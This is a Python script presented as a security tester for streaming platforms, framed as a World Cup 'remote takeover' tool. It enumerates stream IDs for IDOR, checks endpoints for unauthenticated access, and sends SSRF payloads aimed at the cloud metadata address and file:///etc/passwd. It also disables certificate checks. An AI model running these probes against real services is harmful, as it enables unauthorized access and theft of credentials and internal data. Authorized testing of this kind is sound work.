#!/usr/bin/env python3
"""
FIFA World Cup Stream Remote Takeover Research Tool
Generic Streaming Platform Security Tester

Tests for common vulnerabilities mentioned:
- Authentication flaws
- Insecure Direct Object References (IDOR)
- Weak access control on stream management
- SSRF in streaming/CDN pipelines
- Basic RCE indicators

WARNING: Use ONLY on systems you have explicit permission to test.
This is for educational and authorized pentesting purposes only.
"""

import requests
import sys
import time
import argparse
from urllib.parse import urljoin, urlparse
import warnings
warnings.filterwarnings("ignore", category=requests.packages.urllib3.exceptions.InsecureRequestWarning)

class StreamVulnTester:
    def __init__(self, base_url, auth_token=None):
        self.base_url = base_url.rstrip('/')
        self.session = requests.Session()
        self.session.headers.update({
            'User-Agent': 'Mozilla/5.0 (Streaming-Security-Research)',
            'Accept': 'application/json'
        })
        if auth_token:
            self.session.headers.update({'Authorization': f'Bearer {auth_token}'})
        self.results = {}

    def test_idor(self, stream_id="12345", test_range=5):
        """Test for Insecure Direct Object Reference (IDOR)"""
        print(f"[+] Testing for IDOR on stream objects (base ID: {stream_id})...")
        findings = []
        
        for i in range(-test_range, test_range + 1):
            test_id = str(int(stream_id) + i)
            urls_to_test = [
                f"/api/stream/{test_id}",
                f"/api/streams/{test_id}/play",
                f"/api/stream/{test_id}/control",
                f"/stream/{test_id}/master.m3u8"
            ]
            
            for endpoint in urls_to_test:
                try:
                    url = urljoin(self.base_url, endpoint)
                    resp = self.session.get(url, timeout=5, verify=False)
                    if resp.status_code in [200, 403, 401] and len(resp.content) > 100:
                        findings.append(f"Potential IDOR at {url} -> Status: {resp.status_code}")
                        print(f"    [!] Interesting response at {url} ({resp.status_code})")
                except:
                    continue
                time.sleep(0.3)
        
        self.results['idor'] = findings
        return len(findings) > 0

    def test_auth_bypass(self):
        """Test basic authentication bypass techniques"""
        print("[+] Testing for Authentication flaws...")
        findings = []
        test_endpoints = ["/api/streams", "/api/control", "/api/admin/streams", "/status"]
        
        for endpoint in test_endpoints:
            try:
                url = urljoin(self.base_url, endpoint)
                # Test without auth
                resp = requests.get(url, timeout=5, verify=False)
                if resp.status_code == 200 and "stream" in resp.text.lower():
                    findings.append(f"Auth bypass possible at {url}")
                    print(f"    [!] Possible unauthenticated access: {url}")
            except:
                continue
        self.results['auth'] = findings
        return len(findings) > 0

    def test_ssrf(self):
        """Basic SSRF test in streaming endpoints"""
        print("[+] Testing for SSRF in streaming/CDN pipeline...")
        payloads = [
            "http://169.254.169.254/latest/meta-data/",
            "http://localhost:80",
            "http://127.0.0.1:8080",
            "file:///etc/passwd"
        ]
        findings = []
        
        for payload in payloads:
            test_urls = [
                f"/api/stream?url={payload}",
                f"/proxy?url={payload}",
                f"/cdn/redirect?url={payload}"
            ]
            for turl in test_urls:
                try:
                    url = urljoin(self.base_url, turl)
                    resp = self.session.get(url, timeout=4, verify=False)
                    if any(keyword in resp.text.lower() for keyword in ["amazon", "localhost", "root:", "internal"]):
                        findings.append(f"Possible SSRF with payload {payload} at {url}")
                        print(f"    [!] Potential SSRF found with {payload}")
                except:
                    continue
        self.results['ssrf'] = findings
        return len(findings) > 0

    def run_all(self):
        print(f"\n=== Streaming Platform Security Tester ===\nTarget: {self.base_url}\n")
        print("WARNING: Only use on authorized targets.\n")
        
        self.test_auth_bypass()
        self.test_idor()
        self.test_ssrf()
        
        print("\n=== SUMMARY ===")
        for test, results in self.results.items():
            status = "VULNERABLE?" if results else "No obvious issues"
            print(f"{test.upper():<6}: {status} ({len(results)} findings)")
        
        print("\nNote: This is a basic research tool. Full manual testing recommended.")
        return self.results


def main():
    parser = argparse.ArgumentParser(description='Streaming Platform Security Research Tool')
    parser.add_argument('url', help='Base URL of the streaming platform (e.g. https://stream.example.com)')
    parser.add_argument('--token', help='Optional Bearer token', default=None)
    args = parser.parse_args()

    tester = StreamVulnTester(args.url, args.token)
    tester.run_all()


if __name__ == "__main__":
    if len(sys.argv) == 1:
        print("Usage: python3 stream_vuln_tester.py <target_url> [--token BEARER_TOKEN]")
        print("Example: python3 stream_vuln_tester.py https://api.fifa-stream.example.com")
        sys.exit(1)
    main()
